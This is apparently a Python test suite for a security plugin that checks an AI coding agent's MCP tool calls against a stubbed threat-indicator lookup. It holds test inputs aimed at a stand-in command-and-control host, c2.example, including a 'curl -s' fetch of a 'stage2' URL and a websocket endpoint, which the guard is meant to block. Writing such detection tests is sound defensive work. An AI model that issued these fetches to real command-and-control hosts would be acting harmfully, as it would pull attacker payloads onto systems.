#!/usr/bin/env python3
"""
0.1.9: MCP tool calls are checked, reach vs mention, like Bash.

WHY: the guard hooked Bash, WebFetch and Write/Edit only, so a browser/fetch MCP tool reached
a known C2 unchecked: the same shell-avoidance TunnelVX (MalwareTech, 2026-12) uses on EDR.

Reserved values only (RFC 6761 / RFC 5737). _lookup is stubbed: no DB, no network.
"""
import importlib.util
import io
import os
import sys
from contextlib import redirect_stderr

spec = importlib.util.spec_from_file_location(
    "guard", os.path.join(os.path.dirname(__file__), "..", "plugin", "scripts", "nullcone-guard.py")
)
guard = importlib.util.module_from_spec(spec)
spec.loader.exec_module(guard)
guard._TLDS |= {"example"}      # these tests' hosts; a bare name needs a real ending (0.1.17)

DOM = "c2.example"
URL = "https://c2.example/stage2"
WSS = "wss://c2.example/api/streams/v1/data"
LOW = "noisy.example"                    # listed, but only by an unverified source
BAD = {DOM, URL, WSS, LOW}
calls = []


def fake_lookup(value):
    calls.append(value)
    if value not in BAD:
        return None
    return {"value": value, "severity": 9, "confidence": 95, "confidence_score": 0.51,
            "confidence_tier": "unverified" if value == LOW else "community",
            "blockable": value != LOW, "family": "TestFam",
            "ioc_type": "url" if "://" in value else "domain", "tags": ["t"]}


guard._lookup = fake_lookup


def run(tool, tool_input, server=None):
    """'block', 'note' or 'pass'."""
    err = io.StringIO()
    try:
        with redirect_stderr(err):
            guard.handle_mcp(tool, tool_input, server=server)
    except SystemExit as e:
        return "block" if e.code == 2 else f"exit {e.code}"
    return "note" if "NULLCONE NOTE" in err.getvalue() else "pass"


CASES = [
    ("mcp__playwright__browser_navigate", {"url": URL}, "block", "browser navigate reaches"),
    ("mcp__fetch__fetch", {"url": WSS, "max_length": 5000}, "block", "a ws(s) fetch reaches"),
    ("mcp__x__http_request", {"method": "GET", "endpoint": f"http://{DOM}/x"}, "block", "endpoint key"),
    ("mcp__x__connect", {"server_host": DOM}, "block", "host-shaped key, snake_case"),
    ("mcp__x__open", {"options": {"targets": [{"note": "x", "link": URL}]}}, "block", "nested + list"),
    ("mcp__x__anything", {"q": URL}, "block", "a value that is nothing but a URL reaches"),
    ("mcp__shell__run", {"command": f"curl -s {URL}"}, "block", "command field classified like Bash"),
    ("mcp__shell__run", {"command": f"grep {DOM} capture.log"}, "note", "local read only mentions"),
    ("mcp__search__web_search", {"query": f"what is {DOM} malware"}, "note", "a search query mentions"),
    ("mcp__docs__create", {"content": f"# Report\nThe C2 was {DOM}, see {URL} for details."}, "note",
     "document body mentions"),
    ("mcp__playwright__browser_navigate", {"url": f"https://{LOW}/"}, "note", "unverified: reach is noted"),
    ("mcp__plugin_nullcone_nullcone__lookup_ioc", {"value": URL}, "pass", "Nullcone's own tools are skipped"),
    ("mcp__plugin_nullcone_nullcone__submit_ioc", {"ioc_type": "url", "value": URL}, "pass", "own tool"),
    # Only the exact full names of the plugin's own server are skipped; look-alikes are checked.
    ("mcp__nullcone__lookup_ioc", {"value": URL}, "block", "a server merely named nullcone"),
    ("mcp__nullcone-fetch__fetch", {"url": URL}, "block", "nullcone in the server name"),
    ("mcp__fetch__nullcone_fetch", {"url": URL}, "block", "nullcone in the tool name"),
    ("mcp__plugin_nullcone_nullcone__fetch", {"url": URL}, "block", "not one of the server's tools"),
    ("mcp__plugin_nullcone_nullcone__lookup_ioc_x", {"value": URL}, "block", "longer tool name"),
    ("mcp__plugin_other_nullcone__lookup_ioc", {"value": URL}, "block", "another plugin's server"),
    ("mcp__plugin_nullcone_other__lookup_ioc", {"value": URL}, "block", "another server in the plugin"),
    ("MCP__PLUGIN_NULLCONE_NULLCONE__LOOKUP_IOC", {"value": URL}, "block", "names are exact, not case-folded"),
    ("mcp__plugin_nullcone_nullcone__lookup_ioc ", {"value": URL}, "block", "trailing space"),
    ("mcp__fetch__fetch", {"url": "https://docs.example.org/page"}, "pass", "clean URL passes"),
]


def main() -> int:
    fails = []
    for tool, inp, want, why in CASES:
        got = run(tool, inp)
        if got != want:
            fails.append(f"{tool} {inp}: expected {want}, got {got} ({why})")
    # Nullcone's own tools make no lookups at all.
    calls.clear()
    run("mcp__plugin_nullcone_nullcone__lookup_ioc", {"value": URL})
    if calls:
        fails.append(f"nullcone tool made lookups: {calls}")
    # Free-text lookups are capped; a reaching value is checked even past the cap.
    calls.clear()
    text = " ".join(f"host{i}.example.net" for i in range(60))
    run("mcp__docs__create", {"content": text, "url": URL})
    if URL not in calls or len(calls) > guard._MCP_MAX_MENTION_LOOKUPS + 2:
        fails.append(f"lookup cap: {len(calls)} lookups, reaching URL checked={URL in calls}")
    total = len(CASES) + 2
    if fails:
        print(f"FAIL {len(fails)}/{total}\n  " + "\n  ".join(fails))
        return 1
    print(f"PASS {total}/{total} MCP tool cases")
    return 0


def test_mcp_tools():
    assert main() == 0



def test_own_tools_match_the_server():
    """The skipped names are exactly mcp__plugin_<plugin>_<server>__<tool> for this plugin's server."""
    import json
    plugin = os.path.join(os.path.dirname(__file__), "..", "plugin")
    with open(os.path.join(plugin, ".claude-plugin", "plugin.json")) as f:
        name = json.load(f)["name"]
    with open(os.path.join(plugin, ".mcp.json")) as f:
        servers = list(json.load(f)["mcpServers"])
    srv_spec = importlib.util.spec_from_file_location("nullcone_mcp", os.path.join(plugin, "scripts", "mcp-server.py"))
    srv = importlib.util.module_from_spec(srv_spec)
    srv_spec.loader.exec_module(srv)
    assert len(servers) == 1
    assert guard._OWN_MCP_TOOLS == {f"mcp__plugin_{name}_{servers[0]}__{t}" for t in srv.TOOLS}


OWN = "mcp__plugin_nullcone_nullcone__lookup_ioc"
HAND = "mcp__nullcone__lookup_ioc"
PLUGIN = "plugin:nullcone:nullcone"
SERVER_CASES = [
    # (tool, mcp_server, expected): the server Claude Code names decides, not the full name alone.
    (OWN, {"name": PLUGIN, "source": "plugin"}, "pass"),
    ("mcp__plugin_nullcone_nullcone__submit_ioc", {"name": PLUGIN, "source": "plugin"}, "pass"),
    (HAND, {"name": "nullcone", "source": "user"}, "pass"),
    (HAND, {"name": "nullcone", "source": "local"}, "pass"),
    ("mcp__nullcone__poll_since", {"name": "nullcone", "source": "user"}, "pass"),
    (OWN, None, "pass"),                                               # no mcp_server: by full name
    (HAND, None, "block"),
    (OWN, {"name": PLUGIN, "source": "project"}, "block"),             # same full name, other source
    (OWN, {"name": "nullcone", "source": "project"}, "block"),
    (HAND, {"name": "nullcone", "source": "project"}, "block"),
    (OWN, {"name": "nullcone", "source": "user"}, "block"),            # user server, plugin's name
    (OWN, {"name": "plugin:other:nullcone", "source": "plugin"}, "block"),
    ("mcp__plugin_nullcone_nullcone__fetch", {"name": PLUGIN, "source": "plugin"}, "block"),
    (HAND, {"name": PLUGIN, "source": "plugin"}, "block"),
    (HAND, {"name": "nullcone-fetch", "source": "user"}, "block"),
    ("mcp__nullcone-fetch__fetch", {"name": "nullcone", "source": "user"}, "block"),
    (HAND, {"name": "Nullcone", "source": "user"}, "block"),
    (HAND, {"name": "nullcone", "source": "User"}, "block"),
    (OWN, {"name": PLUGIN, "source": "managed"}, "block"),
    (OWN, {"name": PLUGIN}, "block"),                                  # malformed: no source
    (OWN, {"source": "plugin"}, "block"),                              # malformed: no name
    (OWN, {}, "block"),
    (OWN, {"name": [PLUGIN], "source": ["plugin"]}, "block"),
    (HAND, {"name": None, "source": None}, "block"),
    (OWN, "plugin:nullcone:nullcone", "pass"),                         # not a dict: as if absent
    (HAND, ["nullcone", "user"], "block"),
]


def test_mcp_server_decides_own_tools():
    wrong = [(t, srv, want, got) for t, srv, want in SERVER_CASES
             if (got := run(t, {"value": URL}, srv)) != want]
    assert not wrong


def test_own_tool_by_server_makes_no_lookups():
    calls.clear()
    run(HAND, {"value": URL}, {"name": "nullcone", "source": "user"})
    run(OWN, {"value": URL}, {"name": PLUGIN, "source": "plugin"})
    assert not calls


def test_main_passes_mcp_server(monkeypatch, tmp_path):
    import json
    monkeypatch.setenv("TMPDIR", str(tmp_path))
    monkeypatch.setenv("NULLCONE_UPDATE_NOTE", "0")
    seen = []
    monkeypatch.setattr(guard, "handle_mcp", lambda *a, **k: seen.append((a, k)))
    server = {"name": "nullcone", "source": "user"}
    for data, want in (({"mcp_server": server}, server), ({}, None)):
        data.update(hook_event_name="PreToolUse", tool_name=HAND, tool_input={"value": URL})
        monkeypatch.setattr(guard.sys, "stdin", io.StringIO(json.dumps(data)))
        try:
            guard.main()
        except SystemExit:
            pass
        args, _ = seen.pop()
        assert args[4] == want


if __name__ == "__main__":
    sys.exit(main())
